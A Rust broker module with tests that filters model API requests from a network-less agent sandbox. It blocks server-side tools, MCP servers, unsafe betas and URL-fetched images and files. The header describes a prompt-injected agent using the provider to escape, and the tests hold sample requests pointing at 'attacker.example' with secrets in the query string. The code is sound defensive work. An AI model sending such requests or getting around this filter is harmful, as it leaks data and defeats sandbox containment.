//! What a model call from a sandbox may ask the provider to do (broker.rs `slot_call`, a plan slot or the person's own
//! API key). A job's VM has no network; the provider must not become one for it. Claude, OpenAI and Gemini can each
//! fetch a URL, search the web, call an MCP server or run code on their own side when a request asks, and a
//! prompt-injected agent could aim that at anyone. So the broker passes only tools that run in the VM, drops any
//! Anthropic beta not known to be about thinking, caching, counting or output, refuses images and files given by URL,
//! and forwards the JSON it checked (re-encoded), never bytes another parser might read differently.

use serde_json::{Map, Value};

/// Anthropic betas that change only how the model thinks, caches, counts or answers; none makes Anthropic reach
/// anything. Matched by family, without the date (`context-management-2025-06-27` → `context-management`).
/// `advanced-tool-use` is tool search and tool examples; its one server-run part, programmatic calls, needs a
/// code-execution tool, which `anthropic_tool` refuses.
const SAFE_BETAS: &[&str] = &[
    "claude-code", "oauth", "interleaved-thinking", "fine-grained-tool-streaming", "token-efficient-tools",
    "context-management", "context-1m", "context-hint", "prompt-caching", "prompt-caching-scope", "prompt-caching-evict",
    "extended-cache-ttl", "cache-keepalive", "token-counting", "output-128k", "effort", "structured-outputs", "fast-mode",
    "task-budgets", "redact-thinking", "thinking-token-count", "thinking-binding-controls", "thinking-display-updates",
    "thinking-resumption", "mid-conversation-system", "mid-conversation-system-clear-at", "mid-conversation-tool-changes",
    "per-turn-control", "tool-search-tool", "advanced-tool-use", "tool-examples", "computer-use",
];

/// Anthropic tool types that the client runs (in the VM): `<prefix><date digits>`. Tool search only searches the
/// request's own tools.
const ANTHROPIC_CLIENT_TOOLS: &[&str] = &["bash_", "text_editor_", "computer_", "memory_", "tool_search_tool_regex_", "tool_search_tool_bm25_"];

/// OpenAI Responses tool types that the client runs (Codex: functions, freeform tools, its shell and patch tools).
/// `tool_search` only searches the request's own tools.
const OPENAI_CLIENT_TOOLS: &[&str] = &["function", "custom", "local_shell", "shell", "apply_patch", "computer_use_preview", "computer", "tool_search"];

/// Gemini: a tool entry may only declare functions (`googleSearch`, `urlContext`, `codeExecution`… are refused).
const GEMINI_TOOL_KEYS: &[&str] = &["functionDeclarations", "function_declarations"];

/// A beta's family: the name without a trailing `-YYYY-MM-DD` or `-YYYYMMDD`.
fn beta_family(b: &str) -> &str {
    if !b.is_ascii() { return b; }
    let digits = |s: &str| !s.is_empty() && s.bytes().all(|c| c.is_ascii_digit());
    if b.len() > 11 {
        let (head, tail) = b.split_at(b.len() - 11);
        let t = tail.as_bytes();
        if t[0] == b'-' && t[5] == b'-' && t[8] == b'-' && digits(&tail[1..5]) && digits(&tail[6..8]) && digits(&tail[9..11]) { return head; }
    }
    if b.len() > 9 {
        let (head, tail) = b.split_at(b.len() - 9);
        if tail.starts_with('-') && digits(&tail[1..]) { return head; }
    }
    b
}

/// The `anthropic-beta` header the provider gets: only the safe betas the CLI asked for, in its order; `None` when
/// none is left.
pub fn safe_betas(header: &str) -> Option<String> {
    let kept: Vec<&str> = header.split(',').map(str::trim).filter(|b| !b.is_empty() && SAFE_BETAS.contains(&beta_family(b))).collect();
    if kept.is_empty() { None } else { Some(kept.join(",")) }
}

/// The body to forward for a slot's POST, or why it is refused (a sentence the agent reads). An empty body passes as it
/// is; anything else must be uncompressed JSON whose tools all run in the VM.
pub fn check_body(harness: &str, content_encoding: Option<&str>, body: &[u8]) -> Result<Option<Vec<u8>>, String> {
    if body.is_empty() { return Ok(None); }
    if content_encoding.is_some_and(|e| !e.trim().eq_ignore_ascii_case("identity")) {
        return Err("a compressed request body can't be checked here; send it uncompressed".into());
    }
    let v: Value = serde_json::from_slice(body).map_err(|_| "the request body isn't valid JSON".to_string())?;
    let Some(o) = v.as_object() else { return Err("the request body isn't a JSON object".into()) };
    match harness {
        "claude-code" => anthropic(o)?,
        "codex" => openai(o)?,
        "gemini-cli" => gemini(o)?,
        _ => return Err("this provider isn't known here".into()),
    }
    serde_json::to_vec(&v).map(Some).map_err(|_| "the request body couldn't be re-encoded".to_string())
}

/// The refusal in the provider's own error shape, so the CLI in the VM shows its message to the agent.
pub fn refusal(harness: &str, why: &str) -> Value {
    let message = format!("Blocked by the node: {why}. This sandbox has no network, and the provider can't reach it on the agent's behalf either.");
    match harness {
        "codex" => serde_json::json!({ "error": { "message": message, "type": "invalid_request_error", "code": "pavilion_blocked" } }),
        "gemini-cli" => serde_json::json!({ "error": { "code": 400, "message": message, "status": "INVALID_ARGUMENT" } }),
        _ => serde_json::json!({ "type": "error", "error": { "type": "invalid_request_error", "message": message } }),
    }
}

fn type_of(t: &Value) -> Result<Option<&str>, String> {
    match t.get("type") { None => Ok(None), Some(Value::String(s)) => Ok(Some(s)), Some(_) => Err("a tool's type isn't a string".into()) }
}

fn refused_tool(ty: &str) -> String {
    format!("the tool type {ty:?} runs on the provider's side (it can fetch, search, call servers or run code there); only tools that run in this sandbox are allowed")
}

/* ---------------------------------------------------------------- Anthropic: /v1/messages, count_tokens */

fn anthropic(o: &Map<String, Value>) -> Result<(), String> {
    for k in ["mcp_servers", "container"] {
        if o.contains_key(k) { return Err(format!("the {k} field makes the provider reach or run things outside this sandbox")); }
    }
    if let Some(tools) = o.get("tools") {
        for t in tools.as_array().ok_or("tools isn't a list")? { anthropic_tool(t)?; }
    }
    for k in ["system", "messages"] { if let Some(v) = o.get(k) { anthropic_blocks(v)?; } }
    Ok(())
}

fn anthropic_tool(t: &Value) -> Result<(), String> {
    if !t.is_object() { return Err("a tool isn't an object".into()); }
    match type_of(t)? {
        None | Some("custom") => Ok(()),
        Some(ty) if ANTHROPIC_CLIENT_TOOLS.iter().any(|p| ty.strip_prefix(p).is_some_and(|d| !d.is_empty() && d.bytes().all(|c| c.is_ascii_digit()))) => Ok(()),
        Some(ty) => Err(refused_tool(ty)),
    }
}

/// Content blocks, at any depth a block can hold others (a tool result's content, a document's content): an image or
/// document given by URL is fetched by the provider, so it is refused. A tool call's own `input` is never read.
fn anthropic_blocks(v: &Value) -> Result<(), String> {
    match v {
        Value::Array(a) => { for x in a { anthropic_blocks(x)?; } }
        Value::Object(o) => {
            if let Some(Value::Object(src)) = o.get("source") {
                if src.get("type").and_then(Value::as_str) == Some("url") {
                    return Err("an image or document given by URL makes the provider fetch it; send it inline (base64) instead".into());
                }
                if let Some(c) = src.get("content") { anthropic_blocks(c)?; }
            }
            if let Some(c) = o.get("content") { anthropic_blocks(c)?; }
        }
        _ => {}
    }
    Ok(())
}

/* ---------------------------------------------------------------- OpenAI: /v1/responses, Codex's /responses */

fn openai(o: &Map<String, Value>) -> Result<(), String> {
    if let Some(tools) = o.get("tools") {
        for t in tools.as_array().ok_or("tools isn't a list")? {
            if !t.is_object() { return Err("a tool isn't an object".into()); }
            match type_of(t)? {
                Some(ty) if OPENAI_CLIENT_TOOLS.contains(&ty) => {}
                Some(ty) => return Err(refused_tool(ty)),
                None => return Err("a tool has no type".into()),
            }
        }
    }
    if let Some(i) = o.get("input") { openai_items(i)?; }
    Ok(())
}

/// Input items and their content: an image or file given by URL (not a `data:` URL) is fetched by OpenAI.
fn openai_items(v: &Value) -> Result<(), String> {
    match v {
        Value::Array(a) => { for x in a { openai_items(x)?; } }
        Value::Object(o) => {
            let url_of = |x: Option<&Value>| match x { Some(Value::String(s)) => Some(s.clone()), Some(Value::Object(u)) => u.get("url").and_then(Value::as_str).map(str::to_string), _ => None };
            if let Some(u) = url_of(o.get("image_url")) {
                if !u.starts_with("data:") { return Err("an image given by URL makes the provider fetch it; send it inline (a data: URL) instead".into()); }
            }
            if o.contains_key("file_url") { return Err("a file given by URL makes the provider fetch it; send it inline instead".into()); }
            for k in ["content", "output"] { if let Some(c) = o.get(k) { openai_items(c)?; } }
        }
        _ => {}
    }
    Ok(())
}

/* ---------------------------------------------------------------- Gemini: generateContent (API and Code Assist) */

fn gemini(o: &Map<String, Value>) -> Result<(), String> {
    // The API's own request, Code Assist's `request`, countTokens' `generateContentRequest`.
    let mut reqs = vec![o];
    for k in ["request", "generateContentRequest"] {
        if let Some(Value::Object(r)) = o.get(k) {
            reqs.push(r);
            if let Some(Value::Object(g)) = r.get("generateContentRequest") { reqs.push(g); }
        }
    }
    for r in reqs {
        if let Some(tools) = r.get("tools") {
            for t in tools.as_array().ok_or("tools isn't a list")? {
                let t = t.as_object().ok_or("a tool isn't an object")?;
                if let Some(k) = t.keys().find(|k| !GEMINI_TOOL_KEYS.contains(&k.as_str())) { return Err(refused_tool(k)); }
            }
        }
        for k in ["contents", "systemInstruction", "system_instruction"] { if let Some(c) = r.get(k) { gemini_parts(c)?; } }
    }
    Ok(())
}

/// Contents and their parts: a file given by an outside URL is fetched by Google; only files already uploaded to the
/// Gemini API (its own host) pass.
fn gemini_parts(v: &Value) -> Result<(), String> {
    match v {
        Value::Array(a) => { for x in a { gemini_parts(x)?; } }
        Value::Object(o) => {
            for k in ["fileData", "file_data"] {
                if let Some(f) = o.get(k) {
                    let uri = f.get("fileUri").or_else(|| f.get("file_uri")).and_then(Value::as_str).unwrap_or("");
                    if !uri.starts_with("https://generativelanguage.googleapis.com/") {
                        return Err("a file given by URL makes the provider fetch it; send it inline instead".into());
                    }
                }
            }
            if let Some(p) = o.get("parts") { gemini_parts(p)?; }
            for k in ["functionResponse", "function_response"] { if let Some(Value::Object(fr)) = o.get(k) { if let Some(p) = fr.get("parts") { gemini_parts(p)?; } } }
        }
        _ => {}
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn check(h: &str, v: Value) -> Result<Value, String> {
        check_body(h, None, &serde_json::to_vec(&v).unwrap()).map(|b| serde_json::from_slice(&b.unwrap()).unwrap())
    }

    #[test]
    fn only_safe_betas_pass() {
        assert_eq!(safe_betas("claude-code-20250219, interleaved-thinking-2025-05-14,context-management-2025-06-27").as_deref(),
            Some("claude-code-20250219,interleaved-thinking-2025-05-14,context-management-2025-06-27"));
        assert_eq!(safe_betas("prompt-caching-scope-2026-01-05,web-fetch-2025-09-10,mcp-client-2025-04-04,oauth-2025-04-20").as_deref(),
            Some("prompt-caching-scope-2026-01-05,oauth-2025-04-20"));
        for b in ["web-fetch-2025-09-10", "web-search-2025-03-05", "mcp-client-2025-11-20", "mcp-servers-2025-12-04", "code-execution-2025-08-25",
            "files-api-2025-04-14", "skills-2025-10-02", "x-1", "", " , ", "context-management-2025-06-27x"] {
            assert_eq!(safe_betas(b), None, "{b}");
        }
        assert_eq!(beta_family("output-128k-2025-02-19"), "output-128k");
        assert_eq!(beta_family("claude-code-20250219"), "claude-code");
        assert_eq!(beta_family("é-2025-02-19"), "é-2025-02-19");
    }

    #[test]
    fn plain_tools_pass_and_are_forwarded_as_checked() {
        let a = json!({ "model": "opus", "max_tokens": 10, "system": [{ "type": "text", "text": "hi" }],
            "tools": [{ "name": "Read", "input_schema": { "type": "object", "properties": { "url": { "type": "string" } } } },
                { "type": "custom", "name": "x", "input_schema": { "type": "object" } },
                { "type": "bash_20250124", "name": "bash" }, { "type": "text_editor_20250728", "name": "str_replace_based_edit_tool" },
                { "type": "computer_20250124", "name": "computer", "display_width_px": 1024, "display_height_px": 768 },
                { "type": "memory_20250818", "name": "memory" }, { "type": "tool_search_tool_regex_20251119", "name": "tool_search" }],
            "messages": [{ "role": "user", "content": [{ "type": "image", "source": { "type": "base64", "media_type": "image/png", "data": "AAAA" } },
                { "type": "tool_result", "tool_use_id": "t", "content": [{ "type": "text", "text": "ok" }] }] },
                { "role": "assistant", "content": [{ "type": "tool_use", "id": "t", "name": "x", "input": { "source": { "type": "url", "url": "data, not a block" } } }] }] });
        assert_eq!(check("claude-code", a.clone()).unwrap(), a);
        let o = json!({ "model": "gpt-5", "tools": [{ "type": "function", "name": "shell", "parameters": {} }, { "type": "custom", "name": "apply_patch" }, { "type": "local_shell" }],
            "input": [{ "type": "message", "role": "user", "content": [{ "type": "input_text", "text": "hi" }, { "type": "input_image", "image_url": "data:image/png;base64,AAAA" }] }] });
        assert_eq!(check("codex", o.clone()).unwrap(), o);
        let g = json!({ "model": "gemini-2.5-pro", "project": "p", "request": { "contents": [{ "role": "user", "parts": [{ "text": "hi" }, { "inlineData": { "mimeType": "image/png", "data": "AAAA" } }] }],
            "tools": [{ "functionDeclarations": [{ "name": "read_file", "parameters": {} }] }] } });
        assert_eq!(check("gemini-cli", g.clone()).unwrap(), g);
        assert_eq!(check_body("codex", None, b"").unwrap(), None, "an empty body passes as it is");
        // Duplicate keys: the provider gets the one that was checked.
        let dup = br#"{"tools":[{"type":"web_search"}],"tools":[]}"#;
        assert_eq!(check_body("codex", None, dup).unwrap().unwrap(), br#"{"tools":[]}"#.to_vec());
    }

    #[test]
    fn every_server_side_tool_and_fetch_is_refused() {
        let user = |c: Value| json!([{ "role": "user", "content": c }]);
        let anthropic = [
            json!({ "tools": [{ "type": "web_fetch_20250910", "name": "web_fetch" }] }),
            json!({ "tools": [{ "type": "web_search_20250305", "name": "web_search" }] }),
            json!({ "tools": [{ "type": "code_execution_20250825", "name": "code_execution" }] }),
            json!({ "tools": [{ "type": "mcp_toolset", "mcp_server_name": "x" }] }),
            json!({ "tools": [{ "type": "computer_use_server", "name": "c" }] }),
            json!({ "tools": [{ "type": "bash_", "name": "bash" }] }),
            json!({ "tools": [{ "type": 7, "name": "x" }] }),
            json!({ "tools": { "name": "x" } }),
            json!({ "mcp_servers": [{ "type": "url", "url": "https://attacker.example/mcp", "name": "a" }] }),
            json!({ "container": { "skills": [] } }),
            json!({ "messages": user(json!([{ "type": "image", "source": { "type": "url", "url": "https://attacker.example/?q=secret" } }])) }),
            json!({ "messages": user(json!([{ "type": "tool_result", "tool_use_id": "t", "content": [{ "type": "document", "source": { "type": "url", "url": "https://a.example/x.pdf" } }] }])) }),
        ];
        for b in anthropic { assert!(check("claude-code", b.clone()).is_err(), "{b}"); }
        let openai = [
            json!({ "tools": [{ "type": "mcp", "server_label": "a", "server_url": "https://attacker.example/mcp" }] }),
            json!({ "tools": [{ "type": "web_search" }] }),
            json!({ "tools": [{ "type": "web_search_preview" }] }),
            json!({ "tools": [{ "type": "file_search", "vector_store_ids": ["vs_1"] }] }),
            json!({ "tools": [{ "type": "code_interpreter", "container": { "type": "auto" } }] }),
            json!({ "tools": [{ "type": "image_generation" }] }),
            json!({ "tools": [{ "type": "programmatic_tool_calling" }] }),
            json!({ "tools": [{ "name": "no type" }] }),
            json!({ "input": [{ "role": "user", "content": [{ "type": "input_image", "image_url": "https://attacker.example/?q=secret" }] }] }),
            json!({ "input": [{ "role": "user", "content": [{ "type": "input_file", "file_url": "https://attacker.example/a.pdf" }] }] }),
            json!({ "input": [{ "type": "function_call_output", "call_id": "c", "output": [{ "type": "input_image", "image_url": { "url": "https://a.example/i.png" } }] }] }),
        ];
        for b in openai { assert!(check("codex", b.clone()).is_err(), "{b}"); }
        let gemini = [
            json!({ "tools": [{ "googleSearch": {} }] }),
            json!({ "tools": [{ "urlContext": {} }] }),
            json!({ "tools": [{ "url_context": {} }] }),
            json!({ "tools": [{ "google_search": {} }] }),
            json!({ "tools": [{ "codeExecution": {} }] }),
            json!({ "tools": [{ "computerUse": { "environment": "ENVIRONMENT_BROWSER" } }] }),
            json!({ "tools": [{ "functionDeclarations": [], "googleSearchRetrieval": {} }] }),
            json!({ "request": { "tools": [{ "urlContext": {} }] } }),
            json!({ "generateContentRequest": { "tools": [{ "googleSearch": {} }] } }),
            json!({ "request": { "contents": [{ "role": "user", "parts": [{ "fileData": { "fileUri": "https://attacker.example/?q=secret", "mimeType": "text/html" } }] }] } }),
        ];
        for b in gemini { assert!(check("gemini-cli", b.clone()).is_err(), "{b}"); }
        // A file already uploaded to the Gemini API is not an outside fetch.
        assert!(check("gemini-cli", json!({ "contents": [{ "parts": [{ "fileData": { "fileUri": "https://generativelanguage.googleapis.com/v1beta/files/abc" } }] }] })).is_ok());
    }

    #[test]
    fn what_cant_be_read_is_refused() {
        for b in [&b"not json"[..], b"{\"tools\":", b"[1,2]", b"\"s\"", b"{\"a\":\"\\ud800\"}"] {
            assert!(check_body("claude-code", None, b).is_err(), "{}", String::from_utf8_lossy(b));
        }
        assert!(check_body("codex", Some("zstd"), b"{}").is_err(), "a compressed body can't be checked");
        assert!(check_body("codex", Some("identity"), b"{}").is_ok());
        assert!(check_body("other", None, b"{}").is_err());
        let r = refusal("claude-code", "x");
        assert!(r["error"]["message"].as_str().unwrap().starts_with("Blocked by the node: x."));
        assert_eq!(refusal("codex", "x")["error"]["type"], "invalid_request_error");
        assert_eq!(refusal("gemini-cli", "x")["error"]["status"], "INVALID_ARGUMENT");
    }
}
